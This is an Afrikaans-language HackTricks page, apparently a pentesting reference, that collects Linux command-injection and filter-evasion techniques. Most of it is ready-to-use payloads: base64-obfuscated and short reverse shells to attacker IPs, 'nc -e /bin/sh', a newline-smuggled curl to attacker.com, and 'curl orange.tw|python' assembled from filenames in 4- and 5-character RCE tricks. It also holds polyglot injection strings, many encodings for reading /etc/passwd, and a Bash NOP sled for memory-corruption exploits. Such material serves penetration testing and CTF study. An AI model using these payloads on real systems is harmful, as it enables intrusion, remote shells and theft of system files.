# Om Linux-beperkings te omseil

{{#include ../../../banners/hacktricks-training.md}}

## Algemene maniere om beperkings te omseil

Die command-injection- en WAF-evasion-versamelings in PayloadsAllTheThings, Bo0oM se cheat sheet en die twee gekoppelde Secjuice-artikels bied agtergrond vir die variasies in shell-sintaksis in hierdie afdeling.<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[4]](#references)</sup>

Vir hulp met die identifisering van ’n shell sink en die bevestiging van blinde uitvoering, sien [Command Injection](../../../pentesting-web/command-injection.md).

### Reverse Shell

```bash
# Double-Base64 payload
echo "echo $(echo 'bash -i >& /dev/tcp/10.10.14.8/4444 0>&1' | base64 | base64)|ba''se''6''4 -''d|ba''se''64 -''d|b''a''s''h" | sed 's/ /${IFS}/g'
# echo${IFS}WW1GemFDQXRhU0ErSmlBdlpHVjJMM1JqY0M4eE1DNHhNQzR4TkM0NEx6UTBORFFnTUQ0bU1Rbz0K|ba''se''6''4${IFS}-''d|ba''se''64${IFS}-''d|b''a''s''h
```

### Short Rev shell

```bash
#Trick from Dikline
#Get a rev shell with
(sh)0>/dev/tcp/10.10.10.10/443
#Then get the out of the rev shell executing inside of it:
exec >&0
```

### Bypass-paaie en verbode woorde

```bash
# Question mark binary substitution
/usr/bin/p?ng # /usr/bin/ping
nma? -p 80 localhost # /usr/bin/nmap -p 80 localhost

# Wildcard(*) binary substitution
/usr/bin/who*mi # /usr/bin/whoami

# Wildcard + local directory arguments
touch -- -la # -- stops processing options after the --
ls *
echo * #List current files and folders with echo and wildcard

# [chars]
/usr/bin/n[c] # /usr/bin/nc

# Quotes
'p'i'n'g # ping
"w"h"o"a"m"i # whoami
ech''o test # echo test
ech""o test # echo test
bas''e64 # base64

#Backslashes
\u\n\a\m\e \-\a # uname -a
/\b\i\n/////s\h

# $@
who$@ami #whoami

# Transformations (case, reverse, base64)
$(tr "[A-Z]" "[a-z]"<<<"WhOaMi") #whoami -> Upper case to lower case
$(a="WhOaMi";printf %s "${a,,}") #whoami -> transformation (only bash)
$(rev<<<'imaohw') #whoami
bash<<<$(base64 -d<<<Y2F0IC9ldGMvcGFzc3dkIHwgZ3JlcCAzMw==) #base64

# Execution through $0
echo whoami|$0

# Uninitialized variables: A uninitialized variable equals to null (nothing)
cat$u /etc$u/passwd$u # Use the uninitialized variable without {} before any symbol
p${u}i${u}n${u}g # Equals to ping, use {} to put the uninitialized variables between valid characters

# New lines
p\
i\
n\
g # These 4 lines will equal to ping

# Fake commands
p$(u)i$(u)n$(u)g # Equals to ping but 3 errors trying to execute "u" are shown
w`u`h`u`o`u`a`u`m`u`i # Equals to whoami but 5 errors trying to execute "u" are shown

# Concatenation of strings using history
!-1 # This will be substitute by the last command executed, and !-2 by the penultimate command
mi # This will throw an error
whoa # This will throw an error
!-1!-2 # This will execute whoami
```

### Om verbode spasies te omseil

```bash
# {form}
{cat,lol.txt} # cat lol.txt
{echo,test} # echo test

# IFS - Internal field separator, change " " for any other character ("]" in this case)
cat${IFS}/etc/passwd # cat /etc/passwd
cat$IFS/etc/passwd # cat /etc/passwd

# Put the command line in a variable and then execute it
IFS=];b=wget]10.10.14.21:53/lol]-P]/tmp;$b
IFS=];b=cat]/etc/passwd;$b # Using 2 ";"
IFS=,;`cat<<<cat,/etc/passwd` # Using cat twice
#  Other way, just change each space for ${IFS}
echo${IFS}test

# Using hex format
X=$'cat\x20/etc/passwd'&&$X

# Using tabs
echo "ls\x09-l" | bash

# Undefined variables and !
$u $u # This will be saved in the history and can be used as a space, please notice that the $u variable is undefined
uname!-1\-a # This equals to uname -a
```

### Omseiling van terugskuinsstreep en skuinsstreep

```bash
cat ${HOME:0:1}etc${HOME:0:1}passwd
cat $(echo . | tr '!-0' '"-1')etc$(echo . | tr '!-0' '"-1')passwd
```

### Bypass pipes

```bash
bash<<<$(base64 -d<<<Y2F0IC9ldGMvcGFzc3dkIHwgZ3JlcCAzMw==)
```

### Omseiling met hex-kodering

```bash
echo -e "\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64"
cat `echo -e "\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64"`
abc=$'\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64';cat "$abc"
`echo $'cat\x20\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64'`
cat `xxd -r -p <<< 2f6574632f706173737764`
xxd -r -ps <(echo 2f6574632f706173737764)
cat `xxd -r -ps <(echo 2f6574632f706173737764)`
```

### Opdragname sonder letters met oktale aanhaling

Bash se ANSI-C `$'...'`-aanhaling dekodeer oktale ontsnappings wanneer ’n opdragwoord saamgestel word.<sup>[[7]](#references)</sup>

’n Bloklys van letters kan dus misluk as dit steeds `$`, enkel-aanhalingstekens, agterskuinsstrepe, syfers en ’n opdragskeier toelaat. Dit omseil nie invoer wat as ’n korrek aangehaalde data-argument deurgegee word nie.<sup>[[13]](#references)</sup>

In hierdie plaaslike toets staan `:` vir die voorafgaande opdrag, en `\151\144` dekodeer na `id`.<sup>[[7]](#references)</sup> Argumente kan as afsonderlike woorde geënkodeer word wanneer ’n woordskeier beskikbaar is.<sup>[[13]](#references)</sup>

```bash
:;$'\151\144'
```

### Bypass IPs

```bash
# Decimal IPs
127.0.0.1 == 2130706433
```

### Tydgebaseerde data-eksfiltrasie

```bash
time if [ $(whoami|cut -c 1) == s ]; then sleep 5; fi
```

### Kry karakters uit omgewingsveranderlikes

```bash
echo ${LS_COLORS:10:1} #;
echo ${PATH:0:1} #/
```

### DNS-data-eksfiltrasie

Vir out-of-band-callbacks kan ’n collaborator-agtige diens soos Burp Collaborator ’n teikentoepassing laat kommunikeer met ’n eksterne bediener; die bestaande [**pingb**](http://pingb.in)-skakel word behou as historiese verwysing, nie as ’n bewering oor huidige beskikbaarheid nie.<sup>[[6]](#references)</sup>

### Builtins

In ’n beperkte shell is die beskikbare ingeboude opdragte die oorblywende opdragoppervlak vir hierdie voorbeelde; Bash dokumenteer sy ingeboude opdragte en uitvoeringsgrammatika.<sup>[[7]](#references)</sup> Idee van [**devploit**](https://twitter.com/devploit).\
Begin met die bestaande [**shell builtins**](https://www.gnu.org/software/bash/manual/html_node/Shell-Builtin-Commands.html)-skakel, en probeer dan die volgende Bash-spesifieke tegnieke:<sup>[[7]](#references)</sup>

```bash
# Get list of builtins
declare builtins

# In these cases PATH won't be set, so you can try to set it
PATH="/bin" /bin/ls
export PATH="/bin"
declare PATH="/bin"
SHELL=/bin/bash

# Hex
$(echo -e "\x2f\x62\x69\x6e\x2f\x6c\x73")
$(echo -e "\x2f\x62\x69\x6e\x2f\x6c\x73")

# Input
read aaa; exec $aaa #Read more commands to execute and execute them
read aaa; eval $aaa

# Get "/" char using printf and env vars
printf %.1s "$PWD"
## Execute /bin/ls
$(printf %.1s "$PWD")bin$(printf %.1s "$PWD")ls
## To get several letters you can use a combination of printf and
declare
declare functions
declare historywords

# Read flag in current dir
source f*
flag.txt:1: command not found: CTF{asdasdasd}

# Read file with read
while read -r line; do echo $line; done < /etc/passwd

# Get env variables
declare

# Get history
history
declare history
declare historywords

# Disable special builtins chars so you can abuse them as scripts
[ #[: ']' expected
## Disable "[" as builtin and enable it as script
enable -n [
echo -e '#!/bin/bash\necho "hello!"' > /tmp/[
chmod +x [
export PATH=/tmp:$PATH
if [ "a" ]; then echo 1; fi # Will print hello!
```

### Polyglot-opdrag-inspuiting

```bash
1;sleep${IFS}9;#${IFS}';sleep${IFS}9;#${IFS}";sleep${IFS}9;#${IFS}
/*$(sleep 5)`sleep 5``*/-sleep(5)-'/*$(sleep 5)`sleep 5` #*/-sleep(5)||'"||sleep(5)||"/*`*/
```

### Omseil potensiële regexes

```bash
# A regex that only allow letters and numbers might be vulnerable to new line characters
1%0a`curl http://attacker.com`
```

### Bashfuscator

Die volgende aanroep gebruik Bashfuscator, ’n oopbronraamwerk vir Bash-verdoeseling; die bewaarplek-skakel in die kodekommentaar word as navigasie behou.<sup>[[8]](#references)</sup>

```bash
# From https://github.com/Bashfuscator/Bashfuscator
./bashfuscator -c 'cat /etc/passwd'
```

### RCE met 5 karakters

Die volgende twee historiese voorbeelde van 5 karakters word behou as challenge-reproduksies: die primêre challenge-bewaarplek is beskikbaar by [Orange Tsai se bewaarplek](https://github.com/orangetw/My-CTF-Web-Challenges), terwyl die tweede write-up-skakel in die kodeblok navigasie is waarvan die huidige beskikbaarheid nie geverifieer is nie.<sup>[[9]](#references)</sup>

```bash
# From the Orange Tsai BabyFirst Revenge challenge: https://github.com/orangetw/My-CTF-Web-Challenges#babyfirst-revenge
#Orange Tsai solution
## Step 1: generate `ls -t>g` to file "_" to be able to execute ls ordening names by cration date
http://host/?cmd=>ls\
http://host/?cmd=ls>_
http://host/?cmd=>\ \
http://host/?cmd=>-t\
http://host/?cmd=>\>g
http://host/?cmd=ls>>_

## Step2: generate `curl orange.tw|python` to file "g"
## by creating the necesary filenames and writting that content to file "g" executing the previous generated file
http://host/?cmd=>on
http://host/?cmd=>th\
http://host/?cmd=>py\
http://host/?cmd=>\|\
http://host/?cmd=>tw\
http://host/?cmd=>e.\
http://host/?cmd=>ng\
http://host/?cmd=>ra\
http://host/?cmd=>o\
http://host/?cmd=>\ \
http://host/?cmd=>rl\
http://host/?cmd=>cu\
http://host/?cmd=sh _
# Note that a "\" char is added at the end of each filename because "ls" will add a new line between filenames whenwritting to the file

## Finally execute the file "g"
http://host/?cmd=sh g


# Another solution from https://infosec.rm-it.de/2017/11/06/hitcon-2017-ctf-babyfirst-revenge/
# Instead of writing scripts to a file, create an alphabetically ordered the command and execute it with "*"
https://infosec.rm-it.de/2017/11/06/hitcon-2017-ctf-babyfirst-revenge/
## Execute tar command over a folder
http://52.199.204.34/?cmd=>tar
http://52.199.204.34/?cmd=>zcf
http://52.199.204.34/?cmd=>zzz
http://52.199.204.34/?cmd=*%20/h*

# Another curiosity if you can read files of the current folder
ln /f*
## If there is a file /flag.txt that will create a hard link
## to it in the current folder
```

### RCE met 4 karakters

```bash
# In a similar fashion to the previous bypass this one just need 4 chars to execute commands
# it will follow the same principle of creating the command `ls -t>g` in a file
# and then generate the full command in filenames
# generate "g> ht- sl" to file "v"
'>dir'
'>sl'
'>g\>'
'>ht-'
'*>v'

# reverse file "v" to file "x", content "ls -th >g"
'>rev'
'*v>x'

# generate "curl orange.tw|python;"
'>\;\\'
'>on\\'
'>th\\'
'>py\\'
'>\|\\'
'>tw\\'
'>e.\\'
'>ng\\'
'>ra\\'
'>o\\'
'>\ \\'
'>rl\\'
'>cu\\'

# got shell
'sh x'
'sh g'
```

## Read-Only/Noexec/Distroless Bypass

As jy binne ’n lêerstelsel met **read-only- en noexec-beskerming** is, of in ’n **distroless image**, plaas die omgewing beperkings op uitvoering soos gedokumenteer deur Linux `mount(8)` en die Distroless-projek; die gekoppelde bladsy versamel tegnieke om binne dié beperkings te werk.<sup>[[11]](#references)[[12]](#references)</sup>

{{#ref}}
bypass-fs-protections-read-only-no-exec-distroless/
{{#endref}}

## Chroot & other Jails Bypass

{{#ref}}
../../main-system-information/escaping-from-limited-bash.md
{{#endref}}

## Space-Based Bash NOP Sled ("Bashsledding")

Wanneer ’n kwesbaarheid jou gedeeltelike beheer gee oor ’n argument wat uiteindelik `system()` of ’n ander shell bereik, kan die payload se offset onseker wees. Alan Cao en Will Tan beskryf ’n beperkte geval met ’n ingebedde toestel waar ’n shell-payload in geheue-gemapte NVRAM gesprinkel en met spasies voorafgegaan is.<sup>[[5]](#references)</sup>

Daarom kan jy ’n *NOP sled for Bash* skep deur jou werklike opdrag met ’n lang reeks spasies of tab-karakters vooraf te gaan; Bash definieer spasies en tabs as leë karakters wat woorde in ’n eenvoudige opdrag skei.<sup>[[5]](#references)[[7]](#references)</sup>

```bash
# Payload sprayed into an environment variable / NVRAM entry
"                nc -e /bin/sh 10.0.0.1 4444"
# 16× spaces ───┘ ↑ real command
```

As ’n ROP-ketting (of ’n ander primitief vir geheuekorrupsie) ’n wyser na ’n opdragstring deurgee wat enige plek binne die spasieblok begin, kan Bash die oorblywende voorste spasies ontleed totdat dit by die opdrag uitkom; in die aangehaalde router-uitbuiting het dit onseker stringverskuiwings bruikbaar gemaak.<sup>[[5]](#references)[[7]](#references)</sup>

Praktiese gebruiksgevalle in beperkte ingebedde teikens sluit in:<sup>[[5]](#references)</sup>

1. **Geheuegekoppelde konfigurasieblobbe** (bv. NVRAM) wat oor prosesse heen toeganklik is.<sup>[[5]](#references)</sup>
2. Vragkanale waar die aanvaller nie NULL-grepe kan skryf om die vrag in lyn te bring nie (’n algemene aanpassing van die belyningsprobleem).<sup>[[5]](#references)</sup>
3. Ingebedde toestelle met ’n klein BusyBox `ash`/`sh`-omgewing, wat BusyBox as applets in hulpbronbeperkte stelsels dokumenteer.<sup>[[10]](#references)</sup>

> 🛠️️  Kombineer hierdie tegniek met ROP-gadgets wat `system()` in ’n beheerde laboratorium aanroep; die aangehaalde routernavorsing demonstreer hierdie kombinasie op beperkte hardeware.<sup>[[5]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [PayloadsAllTheThings - Opdraginspuiting](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection#exploits)
- [2] [Bo0oM - WAF-omseil-cheat sheet](https://github.com/Bo0oM/WAF-bypass-Cheat-Sheet)
- [3] [Webtoepassing-firewall- (WAF-)ontduikingstegnieke #2 - theMiddle](https://medium.com/secjuice/web-application-firewall-waf-evasion-techniques-2-125995f3e7b0)
- [4] [Webtoepassing-firewall- (WAF-)ontduikingstegnieke #3 - theMiddle](https://www.secjuice.com/web-application-firewall-waf-evasion/)
- [5] [Alan Cao and Will Tan — Ontginning van zero-days in verlate hardeware – Trail of Bits-blog](https://blog.trailofbits.com/2025/07/25/exploiting-zero-days-in-abandoned-hardware/)
- [6] [Burp Collaborator - PortSwigger](https://portswigger.net/burp/documentation/desktop/tools/collaborator)
- [7] [bash(1) — Linux-manbladsy](https://man7.org/linux/man-pages/man1/bash.1.html)
- [8] [Bashfuscator](https://github.com/Bashfuscator/Bashfuscator)
- [9] [My-CTF-Web-Challenges — Orange Tsai](https://github.com/orangetw/My-CTF-Web-Challenges)
- [10] [BusyBox](https://busybox.net/downloads/BusyBox.html)
- [11] [mount(8) — Linux-manbladsy](https://man7.org/linux/man-pages/man8/mount.8.html)
- [12] [Distroless](https://github.com/GoogleContainerTools/distroless)
- [13] [Dojo CTF #36: Shell-ontsnappingsopsomming — YesWeHack](https://www.yeswehack.com/dojo/dojo-ctf-challenge-winners-36)
{{#include ../../../banners/hacktricks-training.md}}
